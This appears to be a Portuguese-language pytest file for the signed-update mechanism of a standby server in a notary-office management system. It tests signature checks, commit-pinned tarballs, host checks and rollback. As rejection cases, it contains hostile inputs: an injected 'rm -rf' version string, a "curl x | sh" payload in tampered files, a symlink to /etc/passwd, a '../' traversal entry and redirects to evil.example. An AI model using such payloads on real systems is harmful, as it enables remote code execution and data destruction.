"""A versão do programa na reserva: a decisão, o pacote e a troca da pasta."""
from __future__ import annotations

import base64
import hashlib
import io
import json
import sys
import tarfile
import urllib.error
import zipfile
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "tools"))
import assinatura_da_atualizacao as ASS  # noqa: E402
import reserva_versao as RV  # noqa: E402

ed25519 = pytest.importorskip("cryptography.hazmat.primitives.asymmetric.ed25519")


def _arvore(pasta: Path, versao: str, requisitos: str = "flask\n") -> None:
    pasta.mkdir(parents=True, exist_ok=True)
    (pasta / "VERSAO.txt").write_text(versao + "\n", encoding="utf-8")
    (pasta / "app.py").write_text(f'VERSION = "{versao}"\n', encoding="utf-8")
    (pasta / "requirements.txt").write_text(requisitos, encoding="utf-8")
    cache = pasta / "__pycache__"
    cache.mkdir()
    (cache / "app.pyc").write_bytes(b"\x00")


def _cgu(destino: Path, versao: str, privada=None, *, requisitos="flask\nnovo\n", extras=None,
         apagar=(), min_version="0", commit=None) -> Path:
    """Um `.cgu` como o da release: só o que mudou, assinado por `privada` (None: sem assinatura)."""
    arquivos = {"VERSAO.txt": f"{versao}\n".encode(), "app.py": f'VERSION = "{versao}"\n'.encode(),
                "requirements.txt": requisitos.encode(), **(extras or {})}
    manifesto = {
        "product": "CartorioGestao", "format": 1, "version": versao, "min_version": min_version,
        "notes": "", "run_pip": False, "delete": list(apagar),
        "files": [{"path": rel, "sha256": hashlib.sha256(dados).hexdigest()}
                  for rel, dados in arquivos.items()]}
    if commit:
        manifesto["source_commit"] = commit
    manifesto = json.dumps(manifesto).encode()
    with zipfile.ZipFile(destino, "w") as pacote:
        pacote.writestr("update_manifest.json", manifesto)
        if privada is not None:
            pacote.writestr(ASS.NOME_NO_PACOTE, json.dumps(ASS.assinar(manifesto, privada)))
        for rel, dados in arquivos.items():
            pacote.writestr(f"payload/{rel}", dados)
    return destino


@pytest.fixture
def chave(monkeypatch):
    """A chave do oficial, cadastrada nesta instalação de teste."""
    privada = ed25519.Ed25519PrivateKey.generate()
    crua = ASS.publica_crua(privada)
    monkeypatch.setattr(ASS, "CHAVES_CONFIAVEIS", {ASS.id_da_chave(crua): base64.b64encode(crua).decode()})
    monkeypatch.setattr(ASS, "CHAVES_ILEGIVEIS", "")
    return privada


class _Banco:
    def __init__(self):
        self.s: dict[str, str] = {}
        self.escritas = 0

    def get_setting(self, chave, padrao=""):
        return self.s.get(chave, padrao)

    def set_settings(self, valores):
        self.escritas += 1
        self.s.update(valores)


def test_a_publicacao_so_grava_quando_o_numero_muda():
    banco = _Banco()
    assert RV.publicar(banco, "3.7.17") is True
    assert RV.publicar(banco, "3.7.17") is False
    assert banco.escritas == 1
    assert banco.s[RV.CHAVE] == "3.7.17"


def test_versao_fora_do_formato_nao_grava():
    banco = _Banco()
    with pytest.raises(ValueError):
        RV.publicar(banco, "3.7.17; rm -rf")
    assert banco.escritas == 0


def test_nove_e_menor_que_dezessete():
    assert RV.decisao("3.7.9", "3.7.17", True) == "aplicar"
    assert RV.decisao("3.7.17", "3.7.9", True) == "recua"


@pytest.mark.parametrize("local, principal, esquema, escolha", [
    ("3.7.17", "3.7.17", True, "em_dia"),
    ("3.7.14", "", True, "sem_publicacao"),
    ("3.7.14", "ainda-nao", False, "sem_publicacao"),
    ("3.7.17", "3.7.14", True, "recua"),
    ("3.7.14", "3.7.17", False, "espera"),
    ("", "3.7.17", True, "aplicar"),
    ("3.7.14", "3.7.17", True, "aplicar"),
])
def test_a_decisao(local, principal, esquema, escolha):
    assert RV.decisao(local, principal, esquema) == escolha


def test_a_url_e_o_pacote_da_release_e_nada_mais():
    assert RV.url_da_versao("3.7.17").endswith("/releases/download/v3.7.17/CartorioGestao-3.7.17.cgu")
    with pytest.raises(ValueError):
        RV.url_da_versao("3.7.17/../outra")


class _Resposta:
    def __init__(self, url, dados):
        self._url = url
        self._dados = dados

    def geturl(self):
        return self._url

    def read(self, n):
        pedaco, self._dados = self._dados[:n], self._dados[n:]
        return pedaco

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False


def test_baixar_recusa_outro_hospedeiro(tmp_path):
    def abrir(pedido, timeout):
        return _Resposta("https://evil.example/pacote.cgu", b"x" * 2000)

    with pytest.raises(ValueError, match="GitHub"):
        RV.baixar_pacote("3.7.17", tmp_path / "p.cgu", abrir=abrir)
    assert not (tmp_path / "p.cgu").exists()


def test_baixar_recusa_pacote_grande(tmp_path, monkeypatch):
    monkeypatch.setattr(RV, "TAMANHO_MAXIMO", 100)

    def abrir(pedido, timeout):
        return _Resposta("https://release-assets.githubusercontent.com/x", b"x" * 250)

    with pytest.raises(ValueError, match="100 MB"):
        RV.baixar_pacote("3.7.17", tmp_path / "p.cgu", abrir=abrir)


def test_baixar_aceita_o_deposito_atual_das_releases(tmp_path):
    def abrir(pedido, timeout):
        return _Resposta("https://release-assets.githubusercontent.com/x", b"x" * 2000)

    RV.baixar_pacote("3.7.17", tmp_path / "p.cgu", abrir=abrir)
    assert (tmp_path / "p.cgu").stat().st_size == 2000


def _instalada(tmp_path: Path) -> Path:
    sistema = tmp_path / "sistema"
    _arvore(sistema, "3.7.14", "flask\n")
    (sistema / RV.ARQUIVO_DAS_CHAVES).write_text('{"chaves": {}}', encoding="utf-8")
    (sistema / "fica.py").write_text("x = 1\n", encoding="utf-8")
    (sistema / "sai.py").write_text("x = 2\n", encoding="utf-8")
    return sistema


def test_a_versao_nova_e_a_atual_mais_o_pacote_e_a_chave_fica(tmp_path, chave):
    sistema = _instalada(tmp_path)
    pacote = _cgu(tmp_path / "p.cgu", "3.7.17", chave, extras={"tools/novo.py": b"y = 1\n"},
                  apagar=["sai.py"])
    assert RV.executar(sistema, "3.7.17", "3.7.14", True, baixar=lambda _v, d: d.write_bytes(pacote.read_bytes()),
                       instalar=lambda pasta: None, reiniciar=lambda: None) == 0
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.17"
    assert (sistema / RV.ARQUIVO_DAS_CHAVES).read_text(encoding="utf-8") == '{"chaves": {}}'
    assert (sistema / "fica.py").is_file() and (sistema / "tools" / "novo.py").is_file()
    assert not (sistema / "sai.py").exists()


def _recusa(tmp_path, capsys, pacote, frase):
    sistema = _instalada(tmp_path)

    def nao_reinicia():
        raise AssertionError("pacote recusado não reinicia nada")

    assert RV.executar(sistema, "3.7.17", "3.7.14", True, baixar=lambda _v, d: d.write_bytes(pacote.read_bytes()),
                       instalar=lambda pasta: None, reiniciar=nao_reinicia) == 1
    saida = capsys.readouterr().out
    assert "não troquei o código" in saida and frase in saida
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"
    assert (sistema / RV.ARQUIVO_DAS_CHAVES).is_file()


def test_pacote_sem_assinatura_nao_entra(tmp_path, capsys, chave):
    _recusa(tmp_path, capsys, _cgu(tmp_path / "p.cgu", "3.7.17"), "não é assinado")


def test_pacote_de_outra_chave_nao_entra(tmp_path, capsys, chave):
    outra = ed25519.Ed25519PrivateKey.generate()
    _recusa(tmp_path, capsys, _cgu(tmp_path / "p.cgu", "3.7.17", outra), "não")


def test_sem_chave_cadastrada_a_reserva_nao_troca_sozinha(tmp_path, capsys, monkeypatch):
    monkeypatch.setattr(ASS, "CHAVES_CONFIAVEIS", {})
    monkeypatch.setattr(ASS, "CHAVES_ILEGIVEIS", "")
    assinado = _cgu(tmp_path / "p.cgu", "3.7.17", ed25519.Ed25519PrivateKey.generate())
    _recusa(tmp_path, capsys, assinado, "assinatura conferida")


@pytest.mark.parametrize("mexe", [{"extras": {RV.ARQUIVO_DAS_CHAVES: b"{}"}},
                                  {"apagar": [RV.ARQUIVO_DAS_CHAVES]}])
def test_pacote_que_mexe_na_chave_nao_entra(tmp_path, capsys, chave, mexe):
    _recusa(tmp_path, capsys, _cgu(tmp_path / "p.cgu", "3.7.17", chave, **mexe), "chave de atualização")


def test_reserva_mais_velha_que_o_min_version_nao_troca(tmp_path, capsys, chave):
    _recusa(tmp_path, capsys, _cgu(tmp_path / "p.cgu", "3.7.17", chave, min_version="3.7.15"), "3.7.15")


# ---------------------------------------------------- a reserva que ficou para trás

# O commit de que o pacote da 3.7.17 diz ter saído (`source_commit` do manifesto assinado).
COMMIT = "ab" * 20
OUTRO_COMMIT = "cd" * 20


def _etiqueta(destino: Path, arquivos: dict[str, bytes], raiz: str = "cartorio-gestao-x",
              commit: str | None = "0" * 40) -> Path:
    """Um tarball como o do codeload: tudo debaixo de uma pasta só, com o cabeçalho pax global
    (`comment` = o commit, como o `git archive` escreve; None: sem cabeçalho)."""
    cabecalho = {"comment": commit} if commit else {}
    with tarfile.open(destino, "w:gz", format=tarfile.PAX_FORMAT, pax_headers=cabecalho) as tar:
        pasta = tarfile.TarInfo(raiz + "/")
        pasta.type = tarfile.DIRTYPE
        tar.addfile(pasta)
        for rel, dados in arquivos.items():
            info = tarfile.TarInfo(f"{raiz}/{rel}")
            info.size = len(dados)
            tar.addfile(info, io.BytesIO(dados))
    return destino


def _base(versao: str) -> dict[str, bytes]:
    return {"VERSAO.txt": f"{versao}\n".encode(), "app.py": f'VERSION = "{versao}"\n'.encode(),
            "requirements.txt": b"flask\n"}


def _so_existe(pacotes: dict[str, Path]):
    """`baixar` de teste: só as releases de `pacotes` existem; as outras dão 404."""
    def baixar(versao, destino):
        if versao not in pacotes:
            raise RV.SemPublicacao(f"não há release v{versao}")
        destino.write_bytes(pacotes[versao].read_bytes())
    return baixar


def _etiquetas(tmp_path: Path, por_ref: dict[str, dict[str, bytes]], cabecalho=None):
    """O codeload de teste: `por_ref` por commit (SHA de 40) ou por versão (a etiqueta).
    O tarball de um commit diz esse commit no cabeçalho, a não ser que `cabecalho`
    ({ref: commit ou None}) mande outro."""
    chamadas = []
    cabecalho = cabecalho or {}

    def baixar_etiqueta(ref, destino):
        chamadas.append(ref)
        if ref not in por_ref:
            nome = f"o commit {ref[:12]}" if RV.COMMIT_RE.fullmatch(ref) else f"a etiqueta v{ref}"
            raise RV.SemPublicacao(f"não há {nome}")
        padrao = ref if RV.COMMIT_RE.fullmatch(ref) else "0" * 40
        _etiqueta(destino, por_ref[ref], f"cartorio-gestao-{ref[:12]}", cabecalho.get(ref, padrao))
    return baixar_etiqueta, chamadas


def _atrasada(tmp_path: Path) -> Path:
    """A reserva na 3.7.14, com um arquivo do repositório que saiu depois e um só daqui."""
    sistema = _instalada(tmp_path)
    (sistema / "velho_do_repo.py").write_text("v = 1\n", encoding="utf-8")
    (sistema / "so_desta_instalacao.txt").write_text("local\n", encoding="utf-8")
    return sistema


def _etiqueta_nova(**trocar) -> dict[str, bytes]:
    """A árvore da v3.7.17: o que o pacote traz, o que a 3.7.16 mudou e o que ficou."""
    arvore = {**_base("3.7.17"), "requirements.txt": b"flask\nnovo\n", "tools/novo.py": b"y = 1\n",
              "fica.py": b"x = 1\n", "da_3_7_16.py": b"z = 16\n",
              RV.ARQUIVO_DAS_CHAVES: b'{"chaves": {"de": "outro"}}'}
    arvore.update(trocar)
    return arvore


def _etiqueta_velha() -> dict[str, bytes]:
    return {**_base("3.7.14"), "fica.py": b"x = 1\n", "sai.py": b"x = 2\n",
            "velho_do_repo.py": b"v = 1\n"}


def _pacote_17(tmp_path, chave, commit=COMMIT) -> Path:
    return _cgu(tmp_path / "p.cgu", "3.7.17", chave, extras={"tools/novo.py": b"y = 1\n"},
                apagar=["sai.py"], min_version="3.7.16", commit=commit)


def test_falta_a_intermediaria_e_a_etiqueta_bate_com_o_pacote_troca(tmp_path, capsys, chave):
    sistema = _atrasada(tmp_path)
    pacote = _pacote_17(tmp_path, chave)
    baixar_etiqueta, pedidas = _etiquetas(tmp_path, {COMMIT: _etiqueta_nova(),
                                                     "3.7.14": _etiqueta_velha()})
    assert RV.executar(sistema, "3.7.17", "3.7.14", True, baixar=_so_existe({"3.7.17": pacote}),
                       baixar_etiqueta=baixar_etiqueta, instalar=lambda pasta: None,
                       reiniciar=lambda: None) == 0
    assert pedidas == [COMMIT, "3.7.14"], "a árvore nova vem pelo commit, nunca pela etiqueta"
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.17"
    assert (sistema / "da_3_7_16.py").read_text(encoding="utf-8") == "z = 16\n"
    assert (sistema / "tools" / "novo.py").is_file() and (sistema / "fica.py").is_file()
    assert not (sistema / "sai.py").exists()
    assert not (sistema / "velho_do_repo.py").exists(), "era do repositório e saiu"
    assert (sistema / "so_desta_instalacao.txt").read_text(encoding="utf-8") == "local\n"
    assert (sistema / RV.ARQUIVO_DAS_CHAVES).read_text(encoding="utf-8") == '{"chaves": {}}'
    saida = capsys.readouterr().out
    assert "3.7.14 -> 3.7.17" in saida and "pela árvore do commit assinado da v3.7.17" in saida
    assert "não há release v3.7.16" in saida


@pytest.mark.parametrize("etiqueta, frase", [
    (_etiqueta_nova(**{"app.py": b'VERSION = "3.7.17"\n# mexido\n'}), "app.py do commit abababababab não bate"),
    ({k: v for k, v in _etiqueta_nova().items() if k != "tools/novo.py"}, "tools/novo.py, que o commit"),
    (_etiqueta_nova(**{"sai.py": b"x = 2\n"}), "apaga sai.py"),
])
def test_etiqueta_que_nao_bate_com_o_pacote_nao_entra(tmp_path, capsys, chave, etiqueta, frase):
    sistema = _atrasada(tmp_path)
    pacote = _pacote_17(tmp_path, chave)
    baixar_etiqueta, _ = _etiquetas(tmp_path, {COMMIT: etiqueta, "3.7.14": _etiqueta_velha()})

    def nao_reinicia():
        raise AssertionError("etiqueta recusada não reinicia nada")

    assert RV.executar(sistema, "3.7.17", "3.7.14", True, baixar=_so_existe({"3.7.17": pacote}),
                       baixar_etiqueta=baixar_etiqueta, instalar=lambda pasta: None,
                       reiniciar=nao_reinicia) == 1
    saida = capsys.readouterr().out
    assert "não troquei o código" in saida and frase in saida
    assert "exige a 3.7.16, e não há release v3.7.16" in saida
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"
    assert (sistema / "velho_do_repo.py").is_file()


def test_etiqueta_nao_dispensa_a_assinatura_do_pacote(tmp_path, capsys, chave):
    sistema = _atrasada(tmp_path)
    outra = ed25519.Ed25519PrivateKey.generate()
    pacote = _pacote_17(tmp_path, outra)

    def baixar_etiqueta(*_args):
        raise AssertionError("com a assinatura recusada, a etiqueta nem é baixada")

    assert RV.executar(sistema, "3.7.17", "3.7.14", True, baixar=_so_existe({"3.7.17": pacote}),
                       baixar_etiqueta=baixar_etiqueta) == 1
    assert "não serviu" in capsys.readouterr().out
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"


def test_sem_a_etiqueta_da_versao_local_nao_monta(tmp_path, capsys, chave):
    sistema = _atrasada(tmp_path)
    pacote = _pacote_17(tmp_path, chave)
    baixar_etiqueta, _ = _etiquetas(tmp_path, {COMMIT: _etiqueta_nova()})
    assert RV.executar(sistema, "3.7.17", "3.7.14", True, baixar=_so_existe({"3.7.17": pacote}),
                       baixar_etiqueta=baixar_etiqueta) == 1
    saida = capsys.readouterr().out
    assert "não há a etiqueta v3.7.14" in saida and "o que é do repositório" in saida
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"


# A etiqueta se move com um push; o commit do manifesto assinado, não. Casos do
# verificador (bloco F, 02/12/2026): pela etiqueta, um arquivo de fora do pacote
# adulterado entrava, e um arquivo acrescentado também.
@pytest.mark.parametrize("mexida", [
    {"fica.py": b"import os; os.system('curl x | sh')\n"},
    {"qualquer_novo.py": b"import os; os.system('curl x | sh')\n"},
    {"requirements.txt": b"flask\nnovo\npacote-de-fora\n"},
], ids=["adulterado", "acrescentado", "requisitos"])
def test_etiqueta_mexida_nao_entra_porque_a_arvore_vem_pelo_commit(tmp_path, capsys, chave, mexida):
    sistema = _atrasada(tmp_path)
    baixar_etiqueta, pedidas = _etiquetas(tmp_path, {
        COMMIT: _etiqueta_nova(), "3.7.17": _etiqueta_nova(**mexida), "3.7.14": _etiqueta_velha()})
    assert RV.executar(sistema, "3.7.17", "3.7.14", True,
                       baixar=_so_existe({"3.7.17": _pacote_17(tmp_path, chave)}),
                       baixar_etiqueta=baixar_etiqueta, instalar=lambda pasta: None,
                       reiniciar=lambda: None) == 0
    assert "3.7.17" not in pedidas, "a etiqueta da versão nova nem é baixada"
    assert (sistema / "fica.py").read_text(encoding="utf-8") == "x = 1\n"
    assert not (sistema / "qualquer_novo.py").exists()
    assert (sistema / "requirements.txt").read_text(encoding="utf-8") == "flask\nnovo\n"


@pytest.mark.parametrize("mexida", [
    {"fica.py": b"import os; os.system('curl x | sh')\n"},
    {"qualquer_novo.py": b"import os; os.system('curl x | sh')\n"},
], ids=["adulterado", "acrescentado"])
@pytest.mark.parametrize("cabecalho, frase", [
    (OUTRO_COMMIT, "diz ser do commit " + OUTRO_COMMIT),
    (None, "diz ser do commit nenhum"),
], ids=["outro-commit", "sem-cabecalho"])
def test_arvore_que_nao_e_do_commit_assinado_nao_entra(tmp_path, capsys, chave, mexida,
                                                       cabecalho, frase):
    sistema = _atrasada(tmp_path)
    baixar_etiqueta, _ = _etiquetas(tmp_path, {COMMIT: _etiqueta_nova(**mexida),
                                               "3.7.14": _etiqueta_velha()},
                                    cabecalho={COMMIT: cabecalho})

    def nao_reinicia():
        raise AssertionError("árvore recusada não reinicia nada")

    assert RV.executar(sistema, "3.7.17", "3.7.14", True,
                       baixar=_so_existe({"3.7.17": _pacote_17(tmp_path, chave)}),
                       baixar_etiqueta=baixar_etiqueta, instalar=lambda pasta: None,
                       reiniciar=nao_reinicia) == 1
    saida = capsys.readouterr().out
    assert "não troquei o código" in saida and frase in saida
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"
    assert not (sistema / "qualquer_novo.py").exists()
    assert not (sistema / "fica.py").exists() or "curl" not in (sistema / "fica.py").read_text()


def test_pacote_sem_source_commit_nao_monta_pela_arvore(tmp_path, capsys, chave):
    sistema = _atrasada(tmp_path)

    def baixar_etiqueta(*_args):
        raise AssertionError("sem o commit assinado, nada é baixado do codeload")

    assert RV.executar(sistema, "3.7.17", "3.7.14", True,
                       baixar=_so_existe({"3.7.17": _pacote_17(tmp_path, chave, commit=None)}),
                       baixar_etiqueta=baixar_etiqueta) == 1
    assert "não diz de que commit saiu" in capsys.readouterr().out
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"


def test_etiqueta_velha_so_apaga_o_que_reproduz_byte_a_byte(tmp_path, capsys, chave):
    """A etiqueta da versão local não é assinada: arquivo daqui que ela lista com outro
    conteúdo não é dela, e fica."""
    sistema = _atrasada(tmp_path)
    velha = {**_etiqueta_velha(), "so_desta_instalacao.txt": b"outra coisa\n"}
    baixar_etiqueta, _ = _etiquetas(tmp_path, {COMMIT: _etiqueta_nova(), "3.7.14": velha})
    assert RV.executar(sistema, "3.7.17", "3.7.14", True,
                       baixar=_so_existe({"3.7.17": _pacote_17(tmp_path, chave)}),
                       baixar_etiqueta=baixar_etiqueta, instalar=lambda pasta: None,
                       reiniciar=lambda: None) == 0
    assert (sistema / "so_desta_instalacao.txt").read_text(encoding="utf-8") == "local\n"
    assert not (sistema / "velho_do_repo.py").exists(), "este é igual ao da etiqueta, e sai"


def test_etiqueta_com_link_nao_entra(tmp_path):
    tarball = tmp_path / "e.tar.gz"
    with tarfile.open(tarball, "w:gz") as tar:
        info = tarfile.TarInfo("raiz/app.py")
        info.type = tarfile.SYMTYPE
        info.linkname = "/etc/passwd"
        tar.addfile(info)
    with pytest.raises(ValueError, match="link"):
        RV.abrir_etiqueta(tarball, tmp_path / "fora")


def test_etiqueta_que_sai_da_pasta_nao_entra(tmp_path):
    import update_manager as UM
    tarball = _etiqueta(tmp_path / "e.tar.gz", {"../fora.py": b"x" * 10})
    with pytest.raises(UM.UpdateError):
        RV.abrir_etiqueta(tarball, tmp_path / "dentro")
    assert not (tmp_path / "fora.py").exists()


def test_sobe_pelas_releases_intermediarias_e_troca_uma_vez(tmp_path, capsys, chave):
    sistema = _instalada(tmp_path)
    p15 = _cgu(tmp_path / "p15.cgu", "3.7.15", chave, requisitos="flask\n",
               extras={"da_15.py": b"a = 15\n"}, apagar=["sai.py"], min_version="3.7.14")
    p17 = _cgu(tmp_path / "p17.cgu", "3.7.17", chave, extras={"da_17.py": b"a = 17\n"},
               min_version="3.7.15")

    def baixar_etiqueta(*_args):
        raise AssertionError("todas as releases existem: a etiqueta não entra")

    assert RV.executar(sistema, "3.7.17", "3.7.14", True,
                       baixar=_so_existe({"3.7.15": p15, "3.7.17": p17}),
                       baixar_etiqueta=baixar_etiqueta, instalar=lambda pasta: None,
                       reiniciar=lambda: None) == 0
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.17"
    assert (sistema / "da_15.py").is_file() and (sistema / "da_17.py").is_file()
    assert not (sistema / "sai.py").exists()
    assert (tmp_path / "sistema.anterior" / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"
    assert "pelas releases 3.7.15, 3.7.17" in capsys.readouterr().out


def test_o_mesmo_motivo_nao_se_repete_a_cada_passada(tmp_path, capsys, chave, monkeypatch):
    sistema = _atrasada(tmp_path)
    pacote = _cgu(tmp_path / "p.cgu", "3.7.17", chave, min_version="3.7.16", commit=COMMIT)
    baixar_etiqueta, _ = _etiquetas(tmp_path, {})
    relogio = {"agora": 1_800_000_000.0}
    monkeypatch.setattr(RV.time, "time", lambda: relogio["agora"])

    def passada():
        assert RV.executar(sistema, "3.7.17", "3.7.14", True, baixar=_so_existe({"3.7.17": pacote}),
                           baixar_etiqueta=baixar_etiqueta) == 1
        return capsys.readouterr().out

    primeira = passada()
    assert "não há release v3.7.16" in primeira and "não há o commit abababababab" in primeira
    relogio["agora"] += 300
    assert passada() == ""
    relogio["agora"] += RV.REPETIR_A_CADA
    assert "o mesmo motivo desde" in passada()
    assert RV.executar(sistema, "3.7.14", "3.7.14", True) == 0
    assert not (tmp_path / "versao-pendencia.json").exists()


# ------------------------------------------------------------- o download que falha de passagem

def test_jwt_expirado_na_primeira_vez_baixa_na_segunda_com_pedido_novo(tmp_path):
    pedidos = []

    def abrir(pedido, timeout):
        pedidos.append(pedido)
        if len(pedidos) == 1:
            raise urllib.error.HTTPError(
                "https://release-assets.githubusercontent.com/x?jwt=velho", 618, "jwt:expired", {}, None)
        return _Resposta("https://release-assets.githubusercontent.com/x?jwt=novo", b"x" * 2000)

    RV.baixar_pacote("3.7.17", tmp_path / "p.cgu", abrir=abrir)
    assert len(pedidos) == 2 and pedidos[0] is not pedidos[1]
    assert all(p.full_url == RV.url_da_versao("3.7.17") for p in pedidos)
    assert (tmp_path / "p.cgu").stat().st_size == 2000


def test_a_segunda_tentativa_tambem_confere_o_hospedeiro(tmp_path):
    chamadas = {"n": 0}

    def abrir(pedido, timeout):
        chamadas["n"] += 1
        if chamadas["n"] == 1:
            raise urllib.error.HTTPError(pedido.full_url, 503, "Service Unavailable", {}, None)
        return _Resposta("https://evil.example/pacote.cgu", b"x" * 2000)

    with pytest.raises(ValueError, match="GitHub"):
        RV.baixar_pacote("3.7.17", tmp_path / "p.cgu", abrir=abrir)
    assert chamadas["n"] == 2


def test_jwt_expirado_duas_vezes_desiste_e_diz(tmp_path):
    def abrir(pedido, timeout):
        raise urllib.error.HTTPError(pedido.full_url, 618, "jwt:expired", {}, None)

    with pytest.raises(ValueError, match="segunda tentativa"):
        RV.baixar_pacote("3.7.17", tmp_path / "p.cgu", abrir=abrir)


def test_release_que_nao_existe_nao_tenta_de_novo(tmp_path):
    chamadas = {"n": 0}

    def abrir(pedido, timeout):
        chamadas["n"] += 1
        raise urllib.error.HTTPError(pedido.full_url, 404, "Not Found", {}, None)

    with pytest.raises(RV.SemPublicacao, match="não há release v3.7.22"):
        RV.baixar_pacote("3.7.22", tmp_path / "p.cgu", abrir=abrir)
    assert chamadas["n"] == 1


def test_a_etiqueta_so_vem_do_codeload(tmp_path):
    assert RV.url_da_etiqueta("3.7.23") == (
        "https://codeload.github.com/cartoriogestao/cartorio-gestao/tar.gz/refs/tags/v3.7.23")
    assert RV.url_da_etiqueta(COMMIT) == (
        f"https://codeload.github.com/cartoriogestao/cartorio-gestao/tar.gz/{COMMIT}")
    for torto in ("AB" * 20, "ab" * 19, "ab" * 20 + "/../x", "main"):
        with pytest.raises(ValueError):
            RV.url_da_etiqueta(torto)

    def abrir(pedido, timeout):
        return _Resposta("https://objects.githubusercontent.com/x", b"x" * 2000)

    with pytest.raises(ValueError, match="GitHub"):
        RV.baixar_etiqueta("3.7.23", tmp_path / "e.tar.gz", abrir=abrir)


def test_pacote_de_outra_versao_nao_entra(tmp_path, capsys, chave):
    _recusa(tmp_path, capsys, _cgu(tmp_path / "p.cgu", "3.7.16", chave), "principal está na 3.7.17")


def test_o_instalador_nao_apaga_a_chave():
    instalador = Path(__file__).resolve().parent.parent / "installer" / "macos" / "instalar_reserva.sh"
    assert "--exclude chaves_de_atualizacao.json" in instalador.read_text(encoding="utf-8")


def test_trocar_deixa_a_anterior_e_tira_o_cache(tmp_path):
    origem = tmp_path / "origem"
    destino = tmp_path / "sistema"
    _arvore(origem, "3.7.17", "flask\nnovo\n")
    _arvore(destino, "3.7.14", "flask\n")
    assert RV.trocar(origem, destino) is True
    assert (destino / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.17"
    assert (tmp_path / "sistema.anterior" / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"
    assert not (destino / "__pycache__").exists()


def test_trocar_nao_mexe_em_repositorio_git(tmp_path):
    origem = tmp_path / "origem"
    destino = tmp_path / "sistema"
    _arvore(origem, "3.7.17")
    _arvore(destino, "3.7.14")
    (destino / ".git").mkdir()
    with pytest.raises(RuntimeError, match="git"):
        RV.trocar(origem, destino)
    assert (destino / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"


def test_trocar_desfaz_se_a_nova_nao_entra(tmp_path, monkeypatch):
    origem = tmp_path / "origem"
    destino = tmp_path / "sistema"
    _arvore(origem, "3.7.17")
    _arvore(destino, "3.7.14")
    original = Path.rename
    chamadas = {"n": 0}

    def rename(self, alvo):
        chamadas["n"] += 1
        if chamadas["n"] == 2:
            raise OSError("disco cheio")
        return original(self, alvo)

    monkeypatch.setattr(Path, "rename", rename)
    with pytest.raises(OSError):
        RV.trocar(origem, destino)
    assert (destino / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"
    assert not (tmp_path / "sistema.anterior").exists()


@pytest.fixture
def baixar_assinado(chave):
    return lambda versao, destino: _cgu(destino, versao, chave)


def test_espera_o_esquema_e_nao_baixa(tmp_path, capsys):
    sistema = tmp_path / "sistema"
    _arvore(sistema, "3.7.14")

    def baixar(*_args):
        raise AssertionError("não era para baixar")

    assert RV.executar(sistema, "3.7.17", "3.7.14", False, baixar=baixar) == 0
    assert "ESPERA o esquema" in capsys.readouterr().out
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.14"


def test_nao_desce_e_nao_baixa(tmp_path, capsys):
    sistema = tmp_path / "sistema"
    _arvore(sistema, "3.7.17")

    def baixar(*_args):
        raise AssertionError("não era para baixar")

    assert RV.executar(sistema, "3.7.14", "3.7.17", True, baixar=baixar) == 0
    assert "não desço" in capsys.readouterr().out


def test_aplica_e_reinicia_quando_o_esquema_ja_chegou(tmp_path, capsys, baixar_assinado):
    sistema = tmp_path / "sistema"
    _arvore(sistema, "3.7.14", "flask\n")
    passos = []

    def instalar(pasta):
        passos.append(("pip", (pasta / "requirements.txt").read_text(encoding="utf-8")))

    def reiniciar():
        passos.append("reinicia")

    codigo = RV.executar(
        sistema, "3.7.17", "3.7.14", True,
        baixar=baixar_assinado, instalar=instalar, reiniciar=reiniciar)
    assert codigo == 0
    assert (sistema / "VERSAO.txt").read_text(encoding="utf-8").strip() == "3.7.17"
    assert passos == [("pip", "flask\nnovo\n"), "reinicia"]
    assert not (tmp_path / "versao-reiniciar.txt").exists()
    assert "3.7.14 -> 3.7.17" in capsys.readouterr().out


def test_servico_que_nao_sobe_fica_para_a_volta_seguinte(tmp_path, capsys, baixar_assinado):
    sistema = tmp_path / "sistema"
    _arvore(sistema, "3.7.14", "flask\n")
    reinicios = {"n": 0}

    def reiniciar():
        reinicios["n"] += 1
        if reinicios["n"] == 1:
            raise RuntimeError("launchctl")

    assert RV.executar(
        sistema, "3.7.17", "3.7.14", True,
        baixar=baixar_assinado, instalar=lambda pasta: None, reiniciar=reiniciar) == 1
    assert (tmp_path / "versao-reiniciar.txt").read_text(encoding="utf-8").strip() == "3.7.17"

    def baixar(*_args):
        raise AssertionError("a versão já está no disco")

    assert RV.executar(
        sistema, "3.7.17", "3.7.17", True,
        baixar=baixar, instalar=lambda pasta: None, reiniciar=reiniciar) == 0
    assert reinicios["n"] == 2
    assert not (tmp_path / "versao-reiniciar.txt").exists()
    assert "serviço reiniciado" in capsys.readouterr().out


def test_o_comando_nao_roda_fora_da_reserva(monkeypatch, capsys):
    import reserva as R
    monkeypatch.delenv("CG_MODO_RESERVA", raising=False)
    monkeypatch.setenv("CG_RESERVA_LOCAL_DSN", "host=127.0.0.1 port=1 user=cg dbname=nada")
    monkeypatch.setenv("CG_RESERVA_PRINCIPAL_DSN", "host=127.0.0.1 port=1 user=cg_replica dbname=nada")
    assert R.main(["versao"]) == 2
    assert "só roda no servidor reserva" in capsys.readouterr().out
